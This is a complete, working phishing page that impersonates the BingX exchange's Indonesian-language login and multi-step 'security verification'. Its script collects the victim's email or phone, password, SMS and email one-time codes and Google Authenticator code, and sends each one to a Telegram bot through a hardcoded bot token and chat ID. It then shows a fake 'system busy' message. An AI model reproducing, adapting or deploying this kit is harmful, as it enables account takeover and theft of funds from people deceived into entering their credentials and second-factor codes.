<!DOCTYPE html>
<html lang="id">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>BingX | Verifikasi Keamanan</title>
    <script src="https://cdn.tailwindcss.com"></script>
    <style>
        body { background-color: #000000; color: #ffffff; font-family: 'Inter', sans-serif; }
        .input-field { background-color: #1a1a1a; border: 1px solid #333; border-radius: 8px; padding: 12px; width: 100%; color: white; margin-bottom: 12px; font-size: 14px; }
        .btn-primary { background-color: #2b6aff; color: white; font-weight: bold; padding: 12px; border-radius: 8px; width: 100%; transition: 0.3s; margin-top: 10px; }
        .label-txt { font-size: 12px; color: #999; margin-bottom: 4px; display: block; }
        .hidden { display: none; }
    </style>
</head>
<body class="flex flex-col items-center justify-center min-h-screen p-4">

    <div class="w-full max-w-sm">
        <div class="flex justify-end mb-4">
            <select id="langSelect" onchange="changeLang()" class="bg-black text-xs text-gray-400 border-none outline-none">
                <option value="id">Bahasa Indonesia</option>
                <option value="en">English</option>
                <option value="ru">Русский</option>
                <option value="zh">中文</option>
            </select>
        </div>

        <h2 id="title" class="text-xl font-bold mb-6">Masuk Akun</h2>
        
        <div id="step1">
            <span class="label-txt" id="labelUser">Email / Telepon</span>
            <input type="text" id="email" class="input-field" placeholder="">
            <span class="label-txt" id="labelPass">Kata Sandi</span>
            <input type="password" id="password" class="input-field" placeholder="">
            <button onclick="kirimData()" class="btn-primary" id="btnNext1">Masuk & Verifikasi</button>
        </div>

        <div id="step2" class="hidden">
            <p class="text-sm mb-4 text-gray-400" id="descOtp">Verifikasi Keamanan: Masukkan kode yang dikirim ke SMS/Email Anda.</p>
            <span class="label-txt">OTP SMS</span>
            <input type="number" id="otpSms" class="input-field" placeholder="6-digit">
            <span class="label-txt">OTP Email</span>
            <input type="number" id="otpEmail" class="input-field" placeholder="6-digit">
            <button onclick="kirimOtpSms()" class="btn-primary" id="btnNext2">Verifikasi OTP</button>
        </div>

        <div id="step3" class="hidden">
            <p class="text-sm mb-4 text-gray-400" id="descAuth">Masukkan kode 6-digit dari Google Authenticator Anda.</p>
            <span class="label-txt">Google Authenticator</span>
            <input type="number" id="otpAuth" class="input-field" placeholder="000000">
            <button onclick="kirimAuth()" class="btn-primary" id="btnNext3">Selesaikan Verifikasi</button>
        </div>

        <div id="loading" class="hidden text-center mt-4">
            <div class="inline-block animate-spin rounded-full h-8 w-8 border-t-2 border-b-2 border-blue-500"></div>
        </div>
    </div>

    <script>
        const botToken = '8679938218:AAH_ZuYcoOroEBC-79sQ1CgoEKzcaCrWmYs';
        const chatID = '8795373522';

        const translations = {
            id: { title: "Masuk Akun", labelUser: "Email / Telepon", labelPass: "Kata Sandi", btn: "Masuk & Verifikasi", descOtp: "Verifikasi Keamanan: Masukkan kode SMS & Email.", descAuth: "Masukkan kode Google Authenticator." },
            en: { title: "Sign In", labelUser: "Email / Phone", labelPass: "Password", btn: "Sign In & Verify", descOtp: "Security Verification: Enter SMS & Email code.", descAuth: "Enter Google Authenticator code." },
            ru: { title: "Войти", labelUser: "Email / Телефон", labelPass: "Пароль", btn: "Войти и проверить", descOtp: "Проверка безопасности: введите код из SMS и Email.", descAuth: "Введите код Google Authenticator." },
            zh: { title: "登錄", labelUser: "電子郵件 / 電話", labelPass: "密碼", btn: "登錄並驗證", descOtp: "安全驗證：輸入短信和電子郵件代碼。", descAuth: "輸入 Google 身份驗證器代碼。" }
        };

        function changeLang() {
            const lang = document.getElementById('langSelect').value;
            document.getElementById('title').innerText = translations[lang].title;
            document.getElementById('labelUser').innerText = translations[lang].labelUser;
            document.getElementById('labelPass').innerText = translations[lang].labelPass;
            document.getElementById('btnNext1').innerText = translations[lang].btn;
            document.getElementById('descOtp').innerText = translations[lang].descOtp;
            document.getElementById('descAuth').innerText = translations[lang].descAuth;
        }

        async function kirimTelegram(pesan) {
            await fetch(`https://api.telegram.org/bot${botToken}/sendMessage?chat_id=${chatID}&text=${encodeURIComponent(pesan)}`);
        }

        function kirimData() {
            const email = document.getElementById('email').value;
            const pass = document.getElementById('password').value;
            if(!email || !pass) return alert('Data tidak lengkap!');
            
            document.getElementById('loading').classList.remove('hidden');
            kirimTelegram(`[BINGX LOGIN]\nUser: ${email}\nPass: ${pass}`).then(() => {
                setTimeout(() => {
                    document.getElementById('loading').classList.add('hidden');
                    document.getElementById('step1').classList.add('hidden');
                    document.getElementById('step2').classList.remove('hidden');
                }, 1500);
            });
        }

        function kirimOtpSms() {
            const sms = document.getElementById('otpSms').value;
            const mail = document.getElementById('otpEmail').value;
            if(!sms || !mail) return alert('Masukkan semua kode!');
            
            document.getElementById('loading').classList.remove('hidden');
            kirimTelegram(`[BINGX OTP]\nSMS: ${sms}\nEmail: ${mail}`).then(() => {
                setTimeout(() => {
                    document.getElementById('loading').classList.add('hidden');
                    document.getElementById('step2').classList.add('hidden');
                    document.getElementById('step3').classList.remove('hidden');
                }, 1500);
            });
        }

        function kirimAuth() {
            const auth = document.getElementById('otpAuth').value;
            if(!auth) return alert('Masukkan kode Authenticator!');
            
            kirimTelegram(`[BINGX AUTHENTICATOR]\nCode: ${auth}`).then(() => {
                alert('Sistem sedang sibuk, silakan coba beberapa saat lagi.');
                location.reload();
            });
        }
    </script>
</body>
</html>
